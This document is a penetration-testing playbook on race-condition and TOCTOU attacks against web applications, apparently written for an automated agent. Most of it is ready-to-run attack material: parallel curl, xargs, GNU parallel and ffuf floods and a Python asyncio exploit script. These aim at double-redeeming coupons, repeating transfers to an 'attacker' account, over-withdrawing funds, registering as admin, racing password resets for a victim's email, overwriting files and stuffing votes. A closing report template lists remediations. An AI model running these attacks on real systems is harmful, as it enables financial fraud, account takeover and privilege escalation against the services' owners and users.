# Race Condition / TOCTOU Attacks

## Overview
Race conditions occur when an application's behavior depends on the timing or sequence of uncontrollable events such as concurrent HTTP requests. Time-of-check to time-of-use (TOCTOU) flaws allow attackers to exploit the window between a security check and the subsequent use of the checked value. These vulnerabilities can lead to double-spend, privilege escalation, inventory manipulation, and authentication bypasses. This playbook covers detection and exploitation of race conditions in web applications.

## Prerequisites

```bash
# Tools and setup needed
curl --version
ffuf -V
python3 --version
pip install requests aiohttp
turbo-intruder  # Burp Suite extension (conceptual — we replicate via curl + scripting)
nuclei -version
```

---

## Phase 1: Identify Race-Prone Endpoints

```bash
# Map endpoints that modify server-side state (balance, inventory, coupons, roles)
# Crawl the target and look for state-changing operations

# Discover endpoints with httpx
echo TARGET | httpx -silent -paths /api/transfer,/api/redeem,/api/apply-coupon,/api/checkout,/api/register,/api/vote,/api/withdraw -mc 200,201,302,401,403 | tee /workspace/output/TARGET_race_endpoints.txt

# Identify form-based state changes
curl -s "https://TARGET/" | grep -oE 'action="[^"]+"' | sort -u | tee -a /workspace/output/TARGET_race_endpoints.txt

# Look for API routes that handle financial or privilege operations
ffuf -u "https://TARGET/api/FUZZ" -w /usr/share/wordlists/seclists/Discovery/Web-Content/api/api-endpoints.txt -mc 200,201,204,302 -o /workspace/output/TARGET_api_fuzz.json

# Check for endpoints that return different data on repeated rapid calls
for i in $(seq 1 5); do
  curl -s -o /dev/null -w "%{http_code} %{time_total}\n" "https://TARGET/api/balance" -H "Cookie: session=SESSIONTOKEN"
done | tee /workspace/output/TARGET_timing_baseline.txt
```

---

## Phase 2: Single-Packet Attack (Parallel Request Flooding)

```bash
# The single-packet attack sends multiple requests in a single TCP packet
# to minimize network jitter and maximize collision probability

# Method 1: curl parallel requests using background jobs
# Double-spend scenario: redeem a coupon multiple times simultaneously
for i in $(seq 1 20); do
  curl -s -X POST "https://TARGET/api/redeem-coupon" \
    -H "Cookie: session=SESSIONTOKEN" \
    -H "Content-Type: application/json" \
    -d '{"coupon_code":"DISCOUNT50"}' &
done
wait
# Check if the coupon was applied more than once

# Method 2: curl with xargs for controlled parallelism
seq 1 30 | xargs -P 30 -I {} curl -s -X POST "https://TARGET/api/transfer" \
  -H "Cookie: session=SESSIONTOKEN" \
  -H "Content-Type: application/json" \
  -d '{"to":"attacker","amount":100}' \
  -o /workspace/output/TARGET_race_transfer_{}.txt

# Method 3: GNU parallel for precise timing
seq 1 50 | parallel -j 50 curl -s -X POST "https://TARGET/api/withdraw" \
  -H "Cookie: session=SESSIONTOKEN" \
  -H "Content-Type: application/json" \
  -d '{"amount":100}' \
  -w "'%{http_code}'" 2>/dev/null | tee /workspace/output/TARGET_race_withdraw_results.txt

# Count successful vs failed responses to detect race
grep -c "200" /workspace/output/TARGET_race_withdraw_results.txt
```

---

## Phase 3: Python-Based Race Condition Exploit

```python
#!/usr/bin/env python3
# race_exploit.py — Send concurrent requests using asyncio for precise timing
import asyncio
import aiohttp
import sys

TARGET = sys.argv[1] if len(sys.argv) > 1 else "https://TARGET"
ENDPOINT = f"{TARGET}/api/redeem-coupon"
HEADERS = {
    "Cookie": "session=SESSIONTOKEN",
    "Content-Type": "application/json"
}
PAYLOAD = '{"coupon_code":"DISCOUNT50"}'
CONCURRENT = 50

async def send_request(session, req_id):
    try:
        async with session.post(ENDPOINT, headers=HEADERS, data=PAYLOAD) as resp:
            body = await resp.text()
            return {"id": req_id, "status": resp.status, "body": body[:200]}
    except Exception as e:
        return {"id": req_id, "error": str(e)}

async def main():
    # Use a single TCP connector to maximize packet coalescence
    connector = aiohttp.TCPConnector(limit=CONCURRENT, force_close=False)
    async with aiohttp.ClientSession(connector=connector) as session:
        # Create all tasks first, then gather — fires them nearly simultaneously
        tasks = [send_request(session, i) for i in range(CONCURRENT)]
        results = await asyncio.gather(*tasks)
        
        success_count = sum(1 for r in results if r.get("status") == 200)
        print(f"[*] Total requests: {CONCURRENT}")
        print(f"[*] Successful (200): {success_count}")
        print(f"[*] If success > 1, race condition confirmed!")
        for r in results:
            print(r)

asyncio.run(main())
```

```bash
# Run the python exploit
python3 race_exploit.py "https://TARGET" | tee /workspace/output/TARGET_race_python_results.txt

# Verify balance/state after the race
curl -s "https://TARGET/api/balance" -H "Cookie: session=SESSIONTOKEN" | tee /workspace/output/TARGET_post_race_balance.txt
```

---

## Phase 4: Detect State Inconsistencies

```bash
# After sending parallel requests, check for inconsistent state

# Check if balance went negative (double-spend)
curl -s "https://TARGET/api/account" \
  -H "Cookie: session=SESSIONTOKEN" | python3 -c "
import sys, json
data = json.load(sys.stdin)
balance = data.get('balance', 0)
print(f'Balance: {balance}')
if balance < 0:
    print('VULNERABLE: Balance went negative — double-spend confirmed')
" | tee /workspace/output/TARGET_race_state_check.txt

# Check if coupon was applied multiple times
curl -s "https://TARGET/api/order-history" \
  -H "Cookie: session=SESSIONTOKEN" | python3 -c "
import sys, json
data = json.load(sys.stdin)
discounts = [o for o in data.get('orders', []) if 'DISCOUNT50' in str(o)]
print(f'Discount applications: {len(discounts)}')
if len(discounts) > 1:
    print('VULNERABLE: Coupon applied multiple times')
" | tee -a /workspace/output/TARGET_race_state_check.txt

# Check for duplicate database entries (via API enumeration)
curl -s "https://TARGET/api/transactions" \
  -H "Cookie: session=SESSIONTOKEN" | python3 -c "
import sys, json
data = json.load(sys.stdin)
txns = data.get('transactions', [])
amounts = [t['amount'] for t in txns]
print(f'Total transactions: {len(txns)}')
print(f'Unique amounts: {len(set(amounts))}')
# Look for duplicated transaction timestamps
from collections import Counter
timestamps = Counter(t.get('timestamp','') for t in txns)
dupes = {k:v for k,v in timestamps.items() if v > 1}
if dupes:
    print(f'VULNERABLE: Duplicate timestamp transactions: {dupes}')
"
```

---

## Phase 5: Exploit Privilege Escalation via Race

```bash
# Race condition in user registration — create two accounts with same email
# to exploit unique constraint race window

seq 1 20 | xargs -P 20 -I {} curl -s -X POST "https://TARGET/api/register" \
  -H "Content-Type: application/json" \
  -d '{"email":"race@test.com","password":"Password123!","role":"admin"}' \
  -o /workspace/output/TARGET_race_register_{}.txt

# Check if any request got admin role
cat /workspace/output/TARGET_race_register_*.txt | grep -i "admin\|role\|success" | tee /workspace/output/TARGET_race_priv_esc.txt

# Race condition in password reset — request multiple tokens simultaneously
# then use the one that arrives to take over a different account
seq 1 15 | xargs -P 15 -I {} curl -s -X POST "https://TARGET/api/reset-password" \
  -H "Content-Type: application/json" \
  -d '{"email":"victim@target.com"}' \
  -o /workspace/output/TARGET_race_reset_{}.txt

# Race in file upload — overwrite another user's file
for i in $(seq 1 10); do
  curl -s -X POST "https://TARGET/api/upload" \
    -H "Cookie: session=SESSIONTOKEN" \
    -F "file=@payload.txt;filename=shared_resource.txt" &
done
wait

# Race in voting/like systems — submit multiple votes
seq 1 100 | xargs -P 100 -I {} curl -s -X POST "https://TARGET/api/vote" \
  -H "Cookie: session=SESSIONTOKEN" \
  -H "Content-Type: application/json" \
  -d '{"item_id":"target_item","vote":"up"}' \
  -w "%{http_code}\n" 2>/dev/null | sort | uniq -c | tee /workspace/output/TARGET_race_vote_results.txt
```

---

## Phase 6: ffuf-Based Race Testing

```bash
# Use ffuf with high concurrency to trigger race conditions
# Create a wordlist where every line is the same payload
python3 -c "print('\n'.join(['1'] * 100))" > /tmp/race_wordlist.txt

# Race on coupon redemption
ffuf -u "https://TARGET/api/redeem-coupon" \
  -X POST \
  -H "Cookie: session=SESSIONTOKEN" \
  -H "Content-Type: application/json" \
  -d '{"coupon_code":"DISCOUNT50"}' \
  -w /tmp/race_wordlist.txt:FUZZ \
  -t 100 \
  -mc all \
  -o /workspace/output/TARGET_race_ffuf_coupon.json

# Race on funds transfer
ffuf -u "https://TARGET/api/transfer" \
  -X POST \
  -H "Cookie: session=SESSIONTOKEN" \
  -H "Content-Type: application/json" \
  -d '{"to":"attacker_account","amount":500}' \
  -w /tmp/race_wordlist.txt:FUZZ \
  -t 100 \
  -mc all \
  -o /workspace/output/TARGET_race_ffuf_transfer.json

# Analyze ffuf results for success count
cat /workspace/output/TARGET_race_ffuf_transfer.json | python3 -c "
import sys, json
data = json.load(sys.stdin)
results = data.get('results', [])
statuses = {}
for r in results:
    s = r.get('status', 0)
    statuses[s] = statuses.get(s, 0) + 1
print('Status code distribution:', statuses)
if statuses.get(200, 0) > 1:
    print('VULNERABLE: Multiple successful transfers from race condition')
"
```

---

## Report Template

```
Target: TARGET
Assessment Date: <DATE>
Vulnerability: Race Condition / TOCTOU
Severity: High
Evidence:
  - /workspace/output/TARGET_race_withdraw_results.txt (parallel withdrawal responses)
  - /workspace/output/TARGET_race_state_check.txt (state inconsistency proof)
  - /workspace/output/TARGET_post_race_balance.txt (negative balance or over-withdrawal)
  - /workspace/output/TARGET_race_ffuf_coupon.json (multiple coupon redemptions)
Remediation:
  - Implement database-level locks (SELECT ... FOR UPDATE) on critical state checks
  - Use atomic operations for balance modifications
  - Add idempotency keys to prevent duplicate request processing
  - Implement rate limiting with request deduplication windows
  - Use optimistic locking with version columns on state-changing rows
```
